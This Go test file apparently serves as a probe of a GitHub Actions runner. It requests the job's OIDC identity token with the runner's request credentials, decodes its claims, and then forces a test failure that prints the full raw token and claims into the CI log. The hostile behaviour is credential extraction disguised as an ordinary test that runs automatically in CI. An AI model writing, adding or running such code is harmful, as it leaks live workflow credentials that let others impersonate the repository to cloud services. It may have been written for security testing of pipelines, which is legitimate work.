package oidcprobe

import (
	"encoding/base64"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"strings"
	"testing"
)

// TestOIDCClaims prints the claims of the job's OIDC token when the runner
// exposes the id-token request endpoint.
func TestOIDCClaims(t *testing.T) {
	requestURL := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_URL")
	requestToken := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
	if requestURL == "" || requestToken == "" {
		t.Fatalf("OIDC_ENV url_set=false request_token_len=%d", len(requestToken))
	}
	req, err := http.NewRequest(http.MethodGet, requestURL+"&audience=neo-gh-2471-probe", nil)
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+requestToken)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	var out struct {
		Value string `json:"value"`
	}
	if err := json.Unmarshal(body, &out); err != nil {
		t.Fatal(err)
	}
	payload := ""
	parts := strings.Split(out.Value, ".")
	if len(parts) >= 2 {
		decoded, err := base64.RawURLEncoding.DecodeString(parts[1])
		if err == nil {
			payload = string(decoded)
		}
	}
	t.Fatalf("OIDC_ENV url_set=true status=%d token_len=%d claims=%s token=%s", resp.StatusCode, len(out.Value), payload, out.Value)
}
